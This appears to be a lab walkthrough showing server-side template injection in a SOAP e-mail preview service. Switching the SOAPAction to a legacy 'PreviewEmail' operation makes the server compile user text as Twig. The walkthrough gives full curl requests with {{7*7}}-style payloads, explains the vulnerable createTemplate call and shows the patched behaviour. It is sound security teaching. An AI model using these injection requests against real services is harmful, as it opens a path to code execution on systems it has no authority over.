# Walkthrough: SOAP e-mail preview SOAPAction (SOAP-02)

**Engine:** Twig 3.31.1 on PHP 8.3.37 (worker `api-soap-email`) · **Account:** `elena.rossi` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/TemplateService`

`xmllint --xpath 'string(//html)' -` (package `libxml2-utils`) prints the preview's HTML unescaped.

## 1. Two operations, one request element

Sign in as `elena.rossi` and copy the key from **My account → API access**. The Developers page lists
TemplateService with `ListTemplates`, `PreviewTemplate` and `ValidateTemplate`. In the WSDL, two operations take
the same request element, and the binding tells them apart by their soapAction:

```bash
curl -s 'http://127.0.0.1:8580/soap/TemplateService?wsdl' \
  | grep -E 'soapAction=|part name="parameters" element="tns:MessageTemplate"'
```

```
    <wsdl:part name="parameters" element="tns:MessageTemplate"/>
    <wsdl:part name="parameters" element="tns:MessageTemplate"/>
      <soap:operation soapAction="urn:nexaflow:templates#ListTemplates" style="document"/>
      <soap:operation soapAction="urn:nexaflow:templates#PreviewTemplate" style="document"/>
      <soap:operation soapAction="urn:nexaflow:templates#PreviewEmail" style="document"/>
      <soap:operation soapAction="urn:nexaflow:templates#ValidateTemplate" style="document"/>
```

`PreviewEmail` is the *preview of a message template with the original mail engine, for integrations built
against TemplateService 1.x*.

## 2. Preview with the documented operation

```bash
curl -s http://127.0.0.1:8580/soap/TemplateService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:templates#PreviewTemplate"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//html)' - | grep Hello
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates">
  <soap:Body>
    <t:MessageTemplate>
      <template>invoice-issued</template>
      <customerAccount>KRD-10053</customerAccount>
      <body>Hello {customer.first_name}, invoice {invoice.number} is attached. {{7*7}}</body>
    </t:MessageTemplate>
  </soap:Body>
</soap:Envelope>
EOF
```

```
<p>Hello Harry, invoice INV-2026-0162 is attached. {{7*7}}</p>
```

The merge tags are filled in and `{{7*7}}` is plain text. Without a SOAPAction header the result is the same:
the body element `MessageTemplate` resolves to the first operation that takes it, `PreviewTemplate`.

## 3. Ask for the other operation

Send the same envelope with the other soapAction:

```bash
curl -s http://127.0.0.1:8580/soap/TemplateService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:templates#PreviewEmail"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//html)' - | grep Hello
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates">
  <soap:Body>
    <t:MessageTemplate>
      <template>invoice-issued</template>
      <customerAccount>KRD-10053</customerAccount>
      <body>Hello {customer.first_name}, invoice {invoice.number} is attached. {{7*7}}</body>
    </t:MessageTemplate>
  </soap:Body>
</soap:Envelope>
EOF
```

```
<p>Hello Harry, invoice INV-2026-0162 is attached. 49</p>
```

The response element is now `PreviewEmailResponse`, and `{{7*7}}` was evaluated. The 1.x mail engine turns
`{customer.first_name}` into Twig (`{{ customer.first_name }}`) and compiles the whole body.

## 4. Compute the designated value

With the two numbers shown on the lab page (here 8439 and 2445):

```bash
curl -s http://127.0.0.1:8580/soap/TemplateService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:templates#PreviewEmail"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --xpath 'string(//html)' - | grep Hello
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaflow:templates">
  <soap:Body>
    <t:MessageTemplate>
      <template>invoice-issued</template>
      <customerAccount>KRD-10053</customerAccount>
      <body>Hello {customer.first_name}, {{8439*2445}}</body>
    </t:MessageTemplate>
  </soap:Body>
</soap:Envelope>
EOF
```

```
<p>Hello Harry, 20633355</p>
```

The lab page reports *The server computed 8439 × 2445 = 20633355 in the api.soap.email response*.

## 5. Why it works

NexaFlow resolves the operation from the SOAPAction header and passes its name to the mail service with the
subject, the body and sample data for the customer. `vulnerablePreview()` uses the merge-tag renderer for
`PreviewTemplate`, but for `PreviewEmail` it translates the merge tags with `tagsToTwig()` and calls
`$twig->createTemplate($body)->render($sample)`: the message is compiled as a Twig template.

## 6. The fix

Switch to the patched build and repeat step 4:

```
<p>Hello Harry, {{8439*2445}}</p>
```

`securePreview()` uses the merge-tag renderer for both operations: documented tags are replaced with sample
values and everything else stays text. The operation name no longer decides whether a message is compiled.
